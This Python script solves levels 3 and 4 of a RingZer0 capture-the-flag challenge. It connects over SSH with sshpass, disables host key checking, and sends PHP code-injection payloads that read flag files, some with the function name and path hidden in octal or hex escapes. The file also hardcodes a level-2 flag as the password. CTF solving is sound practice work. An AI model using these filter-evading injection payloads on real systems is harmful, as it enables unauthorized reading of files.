#!/usr/bin/env python3
import os
import re
import shlex
import subprocess
import sys
import time

HOST = "challenges.ringzer0ctf.com"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9]+")


def run_ssh(user, port, password, payload, timeout=18):
    cmd = [
        "sshpass",
        "-p",
        password,
        "ssh",
        "-o",
        "StrictHostKeyChecking=no",
        "-o",
        "UserKnownHostsFile=/dev/null",
        "-o",
        "PreferredAuthentications=password",
        "-o",
        "PubkeyAuthentication=no",
        "-p",
        str(port),
        f"{user}@{HOST}",
        payload,
    ]
    proc = subprocess.run(cmd, text=True, capture_output=True, timeout=timeout)
    return proc.returncode, proc.stdout + proc.stderr


def php_single_quote(s):
    return "'" + s.replace("\\", "\\\\").replace("'", "\\'") + "'"


def octal_string(s):
    return '"' + "".join(f"\\{ord(c):03o}" for c in s) + '"'


def try_payloads(user, port, password, payloads):
    for name, payload in payloads:
        rc, out = run_ssh(user, port, password, payload)
        print(f"\n=== {user} {name} rc={rc} payload={shlex.quote(payload)} ===")
        print(out)
        flags = FLAG_RE.findall(out)
        if flags:
            return flags[-1], out
    return None, ""


def main():
    nonce = os.environ.get("VERIFY_NONCE", f"probe-{int(time.time())}")
    print(f"NONCE:{nonce}")
    level2_flag = "FLAG-YlxV8cCg84zvUtt595dla5un9EW57BCL"

    level3_payloads = [
        ("source", "''"),
        ("readfile-relative", "readfile('flag.txt');"),
        ("readfile-absolute", "readfile('/home/level3/flag.txt');"),
        (
            "octal-readfile-absolute",
            '$f=' + octal_string("readfile") + ';$f(' + octal_string("/home/level3/flag.txt") + ");",
        ),
        (
            "glob-print",
            'print_r(scandir("."));',
        ),
    ]
    level3_flag, _ = try_payloads("level3", 10225, level2_flag, level3_payloads)
    if not level3_flag:
        print("NO_LEVEL3_FLAG")
        return 2
    print(f"LEVEL3_FLAG:{level3_flag}")

    level4_payloads = [
        ("source", "''"),
        ("readfile-relative", "readfile('flag.txt');"),
        ("readfile-absolute", "readfile('/home/level4/flag.txt');"),
        (
            "octal-readfile-absolute",
            '$f=' + octal_string("readfile") + ';$f(' + octal_string("/home/level4/flag.txt") + ");",
        ),
        (
            "hex-readfile-absolute",
            '$f="\\x72\\x65\\x61\\x64\\x66\\x69\\x6c\\x65";$f("\\x2f\\x68\\x6f\\x6d\\x65\\x2f\\x6c\\x65\\x76\\x65\\x6c\\x34\\x2f\\x66\\x6c\\x61\\x67\\x2e\\x74\\x78\\x74");',
        ),
        ("getcwd", "print(getcwd());"),
        ("dir", 'print_r(scandir("."));'),
    ]
    level4_flag, _ = try_payloads("level4", 10226, level3_flag, level4_payloads)
    if not level4_flag:
        print("NO_LEVEL4_FLAG")
        return 3
    print(f"FLAG:{level4_flag}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
